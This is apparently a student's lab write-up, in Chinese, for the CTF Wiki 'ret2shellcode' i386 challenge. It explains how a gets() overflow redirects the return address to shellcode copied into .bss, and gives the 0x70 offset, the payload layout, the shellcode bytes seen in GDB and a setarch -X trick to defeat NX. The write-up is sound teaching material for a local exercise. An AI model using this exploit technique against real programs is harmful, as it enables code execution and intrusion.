# ret2shellcode 阶段 2 分析

本文记录课程实验 2A 阶段 2 的本地分析与复现。题目来自 CTF Wiki 基础 ROP
页面使用的 `ret2shellcode-example`，与课件第 26-30 页展示的程序一致。

**结论**：`gets` 可越界覆盖 `main` 的返回地址；程序随后用
`strncpy(buf2, buf, 100)` 把输入前 100 字节复制到 `.bss` 的 `buf2`。
将 44 字节的 i386 `execve("/bin/sh")` shellcode 放入前 100 字节，填充
`0x70` 字节后把返回地址改为 `buf2` 的固定地址 `0x0804a080`，即可执行
shellcode。实际验证：默认模式连续 5 次得到 `STAGE2_OK_42`；直接运行
（不设置 READ_IMPLIES_EXEC）则在现代内核上按预期因 NX 失败。

## 1. 题目获取与校验

| 项目 | 内容 |
| --- | --- |
| 题目 | CTF Wiki 基础 ROP 示例 `ret2shellcode-example` |
| 来源仓库 | <https://github.com/ctf-wiki/ctf-challenges> |
| 来源提交 | `18d67d158d0729fca20597723c763f475f7968cd`（master，2025-05-01） |
| 源文件路径 | `pwn/linux/user-mode/stackoverflow/ret2shellcode/ret2shellcode-example/ret2shellcode` |
| GitHub blob SHA-1 | `3ee805cc8eac6c775ebf97bf592f7eae64ffe66a` |
| 下载日期（UTC） | 2026-11-29 |
| 文件大小 | 9708 字节 |
| SHA-256 | `ef0b9645c0c5609d88865f831bf2deeb3ab96348ef48fe369f14c8725b17152d` |

本地文件位于 `cases/ret2shellcode/target/ret2shellcode`。上游仓库未声明
允许再分发的许可证，因此该二进制不提交到本仓库，`target/` 已在
`.gitignore` 中忽略。

获取与校验（在项目根目录执行）：

```bash
mkdir -p cases/ret2shellcode/target
curl -L -o cases/ret2shellcode/target/ret2shellcode \
  https://raw.githubusercontent.com/ctf-wiki/ctf-challenges/master/pwn/linux/user-mode/stackoverflow/ret2shellcode/ret2shellcode-example/ret2shellcode
chmod +x cases/ret2shellcode/target/ret2shellcode
sha256sum cases/ret2shellcode/target/ret2shellcode
# 应输出 ef0b9645c0c5609d88865f831bf2deeb3ab96348ef48fe369f14c8725b17152d
```

用 `git hash-object` 核对下载内容与上游 blob 一致：

```text
3ee805cc8eac6c775ebf97bf592f7eae64ffe66a
```

## 2. 文件与架构

```text
ELF 32-bit LSB executable, Intel i386, version 1 (SYSV), dynamically linked,
interpreter /lib/ld-linux.so.2, for GNU/Linux 2.6.24,
BuildID[sha1]=47e6d638fe0f3a3ff4695edb8b6c7e83461df949,
with debug_info, not stripped
```

- 32 位 i386，动态链接，只依赖 `libc.so.6`。
- 未去除符号表，`main`、`buf2` 等符号可直接读取。
- 运行时环境：WSL2 / Ubuntu 22.04.5，内核
  `6.6.87.2-microsoft-standard-WSL2`，glibc 2.35，GDB 12.1。

## 3. 保护机制与实际执行权限

`checksec`（pwntools 4.15.1）实际输出：

```text
RELRO:      Partial RELRO
Stack:      No canary found
NX:         NX enabled on new kernels
PIE:        No PIE (0x8048000)
Stack:      Executable
RWX:        Has RWX segments
Stripped:   No
Debuginfo:  Yes
```

程序头（`readelf -lW`）：

```text
LOAD      0x000000 0x08048000 0x08048000 0x00768 0x00768 R E 0x1000
LOAD      0x000f08 0x08049f08 0x08049f08 0x00128 0x001dc RW  0x1000
GNU_STACK 0x000000 0x00000000 0x00000000 0x00000 0x00000 RWE 0x10
```

| 保护 | 实际状态 | 对本题的影响 |
| --- | --- | --- |
| RELRO | Partial | 与本题无关。 |
| Stack Canary | 未启用 | 覆盖返回地址没有保护值检查。 |
| NX | 取决于内核；本环境为启用 | `buf2` 所在数据段默认是 `rw-p`，跳转到 `buf2` 会触发 NX。见 3.1。 |
| PIE | 未启用 | `buf2` 固定为 `0x0804a080`，返回地址可直接写常量。 |
| ASLR | 系统开启（`randomize_va_space = 2`） | 本题使用固定 `.bss` 地址，不依赖栈或 libc 的随机地址。 |

`checksec` 的 `NX: NX enabled on new kernels` 是 pwntools 对
“i386 + 可执行栈”这一组合的谨慎提示：`PT_GNU_STACK` 为 `RWE`，静态检查
无法确定内核是否会给整个进程设置 `READ_IMPLIES_EXEC`，因此 `ELF.nx`
返回 `None`（而不是 `True`/`False`）。`RWX: Has RWX segments` 来自
pwntools 在 `nx is None` 时的兜底逻辑：列出所有可写段（本题包括 RW 的
`PT_LOAD`、RW 的 `PT_DYNAMIC` 和 RWE 的 `PT_GNU_STACK`）。它不表示
`.bss` 段一定可执行，实际权限要看运行时映射。

### 3.1 关键环境差异：`buf2` 是否可执行

在 Linux 内核 6.6（本环境）直接运行时，`/proc/<pid>/maps` 显示：

```text
0x8048000 0x8049000 r-xp  ret2shellcode
0x8049000 0x804a000 r--p  ret2shellcode
0x804a000 0x804b000 rw-p  ret2shellcode   <- buf2 所在数据段，不可执行
0xfffdd000 0xffffe000 rwxp [stack]
```

因此课件中“把返回地址覆盖为 `buf2` 地址”的原始 payload 在默认内核上
会在 `ret` 后触发 NX，进程收到 SIGSEGV。`solve.py --direct --check` 的
实际现象是：已经看到 `bye bye ~`，随后 shell 读取报 EOF，验证失败。

原因：该二进制的 `GNU_STACK` 为 `RWE`。在 Linux < 5.8 的 x86 上，
可执行栈会使内核设置 `READ_IMPLIES_EXEC`，从而把所有可读页（包括
`.bss`）标记为可执行；对本题这种 `RWE` 可执行栈，Linux >= 5.8 的 x86
不再这样做（缺少 `PT_GNU_STACK` 的情形另论，见 pwntools `ELF.nx`
文档引用的内核规则）。课件截图中的 Kali 环境应当处于旧内核或已设置
该 personality，所以 `buf2` 为 RWX。

**本实验的复现方式**：用

```bash
setarch i386 -X ./ret2shellcode
```

启动题目。`-X` 仅对本次进程设置 `READ_IMPLIES_EXEC`，不修改系统的
全局 NX/ASLR 配置，也不改变二进制文件。此时 GDB 观察到的映射为：

```text
0x804a000 0x804b000 rwxp ret2shellcode   <- buf2 可执行
0xffb55000 0xffb76000 rwxp [stack]
```

这正对应课件中“存在一个 rwx 内存区域，且程序会向该区域写数据”的条件：
`strncpy` 把 shellcode 写入 `buf2`，`buf2` 在该兼容模式下可执行。
`--direct` 保留为对照，用于观察现代内核的默认 NX 行为。

对应的 GDB 脚本：默认映射用 `debug/check_maps_default.gdb`，
`setarch -X` 映射用 `debug/check_maps.gdb`（脚本内含
`set exec-wrapper setarch i386 -X`）。

## 4. 输入路径与漏洞成因

关键源码（上游 `ret2shellcode.c`）：

```c
char buf2[100];

int main(void)
{
    setvbuf(stdout, 0LL, 2, 0LL);
    setvbuf(stdin, 0LL, 1, 0LL);

    char buf[100];

    printf("No system for you this time !!!\n");
    gets(buf);
    strncpy(buf2, buf, 100);
    printf("bye bye ~");

    return 0;
}
```

源码中的 `printf("No system for you this time !!!\n")` 带换行，GCC 将其
优化为 `puts@plt`（反汇编 `0x08048587`）；这不影响输入路径与 payload。

`main` 的关键反汇编：

```asm
0804852d <main>:
 804852d: 55                    push   ebp
 804852e: 89 e5                 mov    ebp,esp
 8048530: 83 e4 f0              and    esp,0xfffffff0
 8048533: 83 c4 80              add    esp,0xffffff80
 ...
 804858c: 8d 44 24 1c           lea    eax,[esp+0x1c]
 8048590: 89 04 24              mov    DWORD PTR [esp],eax
 8048593: e8 38 fe ff ff        call   80483d0 <gets@plt>
 8048598: c7 44 24 08 64 00 00  mov    DWORD PTR [esp+0x8],0x64
 80485a0: 8d 44 24 1c           lea    eax,[esp+0x1c]
 80485a4: 89 44 24 04           mov    DWORD PTR [esp+0x4],eax
 80485a8: c7 04 24 80 a0 04 08  mov    DWORD PTR [esp],0x804a080
 80485af: e8 6c fe ff ff        call   8048420 <strncpy@plt>
 80485b4: c7 04 24 80 86 04 08  mov    DWORD PTR [esp],0x8048680
 80485bb: e8 00 fe ff ff        call   80483c0 <printf@plt>
 80485c0: b8 00 00 00 00        mov    eax,0x0
 80485c5: c9                    leave
 80485c6: c3                    ret
```

输入路径：

```text
main
  -> gets(buf)               写入 [esp+0x1c] 开始的栈缓冲区，无长度限制
  -> strncpy(buf2, buf, 100) 复制输入前 100 字节到 .bss 的 buf2
  -> printf("bye bye ~")
  -> leave; ret              使用被 gets 覆盖的返回地址
```

`buf2` 是 `.bss` 中的 100 字节全局数组（`readelf -s`：`0x0804a080`，
size 100），所以地址在 No PIE 下固定。

## 5. 偏移推导与栈布局

`main` 的序言与阶段 1 相同：入口 `esp = E`（`E ≡ 12 mod 16`），
`push ebp`、`and esp,-16`、`add esp,-0x80` 后 `esp = ebp-0x88`，
`lea eax,[esp+0x1c]` 得 `s = ebp-0x6c`。因此：

- `s` 到保存的 `ebp`：`0x6c`；
- 返回地址在 `ebp+4`，覆盖距离 `0x6c + 4 = 0x70`。

GDB 在 `call gets`（`0x08048593`）处实测：

```text
s(eax) = 0xffffd27c
ebp    = 0xffffd2e8
ebp-s  = 0x6c (108)
return address at 0xffffd2ec
```

（若 GDB 用 `%p` 打印 32 位 `eax`，会显示为 64 位符号扩展
`0xffffffffffffd27c`；这里取低 32 位。对应脚本 `debug/check_stack.gdb`
使用 `(unsigned int)` 输出。）

栈布局：

```text
高地址
+----------------------------+
| main 的返回地址             |  ebp+4，payload 偏移 0x70，改写为 0x0804a080
+----------------------------+
| 保存的 main ebp             |  ebp，   payload 偏移 0x6c
+----------------------------+
| 8 字节对齐间隙/填充          |  ebp-8 .. ebp
+----------------------------+
| char buf[100] / s          |  ebp-0x6c .. ebp-8
+----------------------------+
| 其余局部空间与调用参数区     |
+----------------------------+
| ...                        |  esp = ebp-0x88
+----------------------------+
低地址
```

payload：

```text
shellcode（44 字节）        gets 写入栈，同时被 strncpy 复制到 buf2
'A' 填充到 0x70             覆盖保存的 ebp 与对齐间隙
p32(0x0804a080)             覆盖 main 返回地址，指向 buf2
```

`strncpy` 只复制前 100 字节，因此 shellcode 必须放在前 100 字节内，
且不能含 NUL（否则 `strncpy` 提前停止）。pwntools 4.15.1 为 i386 生成的
`shellcraft.sh()` 长度为 44 字节，实测不含 NUL 和换行，满足条件。

## 6. 复现脚本与验证

### 6.1 脚本

`cases/ret2shellcode/solve.py` 的默认行为：

- 用 `asm(shellcraft.sh())` 生成 44 字节 shellcode；
- 构造 `shellcode.ljust(0x70, b"A") + p32(0x0804a080)`；
- 用 `setarch i386 -X` 启动本地题目进程；
- `--check` 在 `printf("bye bye ~")` 之后发送
  `echo STAGE2_OK_$((40 + 2))`，核对 `STAGE2_OK_42`。

`--direct` 不使用 `setarch -X`，用于对照现代内核下 `buf2` 的 NX 行为。
脚本只启动本地题目进程，不连接任何外部服务。

运行：

```bash
cd /mnt/d/security-labs/rop-2a-2026
source .venv/bin/activate
python cases/ret2shellcode/solve.py --check            # 复现课件路径
python cases/ret2shellcode/solve.py --check --direct   # 观察默认内核 NX 失败
```

### 6.2 控制流验证

用“44 字节 shellcode + 68 字节 `A` 填充到 `0x70` + `p32(0x0804a080)`”
作为输入，在 `main` 的 `ret`（`0x080485c6`）处断下并单步。对应脚本：
`debug/make_inputs.py`、`debug/check_flow.gdb`。

```text
before ret: eip=0x80485c6 esp=0xff9fdeac
return address on stack = 0x804a080
0x0804a080 in buf2 ()
after ret:  eip=0x804a080 esp=0xff9fdeb0
0x804a080 <buf2>: 0x6a 0x68 0x68 0x2f 0x2f 0x2f 0x73 0x68
0x804a088 <buf2+8>: 0x2f 0x62 0x69 0x6e 0x89 0xe3 0x68 0x01
...
0x804a0a8 <buf2+40>: 0x0b 0x58 0xcd 0x80 0x41 0x41 0x41 0x41
=> 0x804a080 <buf2>: push   $0x68
   0x804a082 <buf2+2>: push   $0x732f2f2f
   0x804a087 <buf2+7>: push   $0x6e69622f
```

证明：

1. 栈上的返回地址被改写为 `0x0804a080`；
2. `ret` 后 `eip` 正是 `buf2`；
3. `buf2` 中保存的 44 字节与 shellcode 一致，后接 `'A'` 填充；
4. 随后的指令是 shellcode 的 `push` 序列。

### 6.3 实际结果

默认模式（`setarch i386 -X`）连续运行 5 次，全部通过：

```text
[*] shellcode 长度：44 字节
[*] payload 长度：116 字节，目标地址：0x804a080
[*] 启动方式：setarch i386 -X
[+] 验证通过：shellcode 进程执行了 echo STAGE2_OK_42
```

`--direct` 模式在本环境（内核 6.6）失败：

```text
[!] shell 在返回标记前结束（EOF）
[!] 验证失败：未确认 shellcode 启动了 shell（--direct 模式下这是现代内核的 NX 预期结果）
```

这不是偏移或地址错误：GDB 在 `setarch -X` 下已确认返回地址和 `buf2`
内容正确；失败原因是默认内核把 `buf2` 映射为 `rw-p`。

### 6.4 失败与修正记录

1. 最初直接按课件 payload 运行，`ret` 到 `buf2` 后进程崩溃，`--check`
   收不到标记。检查 `readelf` 与 `/proc/<pid>/maps` 后确认：`.bss` 所在
   LOAD 段是 `RW`，内核 6.6 未因可执行栈设置 `READ_IMPLIES_EXEC`，所以
   `buf2` 不可执行。修正为仅对该进程使用 `setarch i386 -X`，恢复课件的
   旧内核语义；重新运行 5/5 通过。系统的全局 NX/ASLR 未修改。
2. GDB 最初尝试在 `0x0804a080` 预插断点，报
   `Cannot insert breakpoint 1 / Cannot access memory at address 0x804a080`。
   改为在 `main` 的 `ret` 处断下，先检查栈上的返回地址，再用 `si` 单步
   进入 `buf2`，成功观察到完整 shellcode（最终脚本
   `debug/check_flow.gdb`）。这是调试器插桩方式的问题，不是 payload 失败。

## 7. 限制与结论失效条件

- `buf2` 的固定地址依赖 No PIE；若开启 PIE，需要先获得运行时基址。
- 偏移依赖该二进制的编译布局；重新编译或换版本可能改变 `s` 的位置。
- 本题的 `buf2` 执行依赖 `READ_IMPLIES_EXEC`（旧内核行为或
  `setarch -X`）。在默认的现代内核上，`.bss` 是 NX，课件的原始
  payload 会失败；不能把“`buf2` 可执行”当作该二进制的固有属性。
- `strncpy(buf2, buf, 100)` 只复制前 100 字节，shellcode 必须不超过
  100 字节且不含 NUL；`gets` 也要求不能有换行。
- 若启用 canary，覆盖返回地址前会触发检查。
- shellcode 启动的是题目进程的本地 shell，权限与启动题目进程的用户
  相同，不代表获得宿主机管理员权限。
- `setarch -X` 只影响被启动的进程，退出即恢复；不是全局关闭 NX 的
  环境准备步骤。

## 8. 干净环境的复现步骤

```bash
# 1. 克隆仓库并进入目录
git clone https://github.com/zhangxiaopenpen/rop-2a-2026.git
cd rop-2a-2026

# 2. 建立独立虚拟环境并安装依赖
python3 -m venv .venv
source .venv/bin/activate
pip install -r requirements.txt

# 3. 获取题目二进制并校验
mkdir -p cases/ret2shellcode/target
curl -L -o cases/ret2shellcode/target/ret2shellcode \
  https://raw.githubusercontent.com/ctf-wiki/ctf-challenges/master/pwn/linux/user-mode/stackoverflow/ret2shellcode/ret2shellcode-example/ret2shellcode
chmod +x cases/ret2shellcode/target/ret2shellcode
sha256sum cases/ret2shellcode/target/ret2shellcode
# 必须为 ef0b9645c0c5609d88865f831bf2deeb3ab96348ef48fe369f14c8725b17152d

# 4. 复现（默认使用 setarch -X）
python cases/ret2shellcode/solve.py --check
```

## 9. 验收对照

| 阶段 2 验收项 | 对应内容 |
| --- | --- |
| 题目来源、版本、架构和哈希 | 第 1、2 节 |
| 输入数据、目标存储区域与执行权限的关系 | 第 3、4 节 |
| 实际执行区域的权限 | 第 3.1、6.2 节 |
| 为何该题具备利用条件 | 第 3.1、5 节 |
| 偏移与 payload 推导 | 第 5 节 |
| 复现脚本只针对本地授权题目 | 第 6.1 节 |
| 成功、失败、修正和限制 | 第 6.3、6.4、7 节 |
| Git 提交只包含阶段 2 相关文件 | 提交前检查暂存区 |

## 10. 提交记录

- 阶段 2 主体提交：`7145d63`（新增分析文档、复现脚本、校验和与来源记录）。
- 后续文档修正提交：见 `git log --oneline -- cases/ret2shellcode`。
- 远端分支：`origin/main`；推送后用
  `git ls-remote origin refs/heads/main` 核对与本地 `HEAD` 一致。

## 参考资料

- 课程课件《实验 2 讲解 2026.pdf》，第 26-30 页。
- CTF Wiki 基础 ROP：<https://ctf-wiki.org/pwn/linux/user-mode/stackoverflow/x86/basic-rop/>
- 题目仓库：<https://github.com/ctf-wiki/ctf-challenges/tree/master/pwn/linux/user-mode/stackoverflow/ret2shellcode/ret2shellcode-example>
- 题目源码与参考脚本来自上述仓库（`ret2shellcode.c`、`exploit.py`）；本文的
  偏移推导、运行时权限分析、GDB 验证、脚本与失败修正记录为本次实验实际完成。
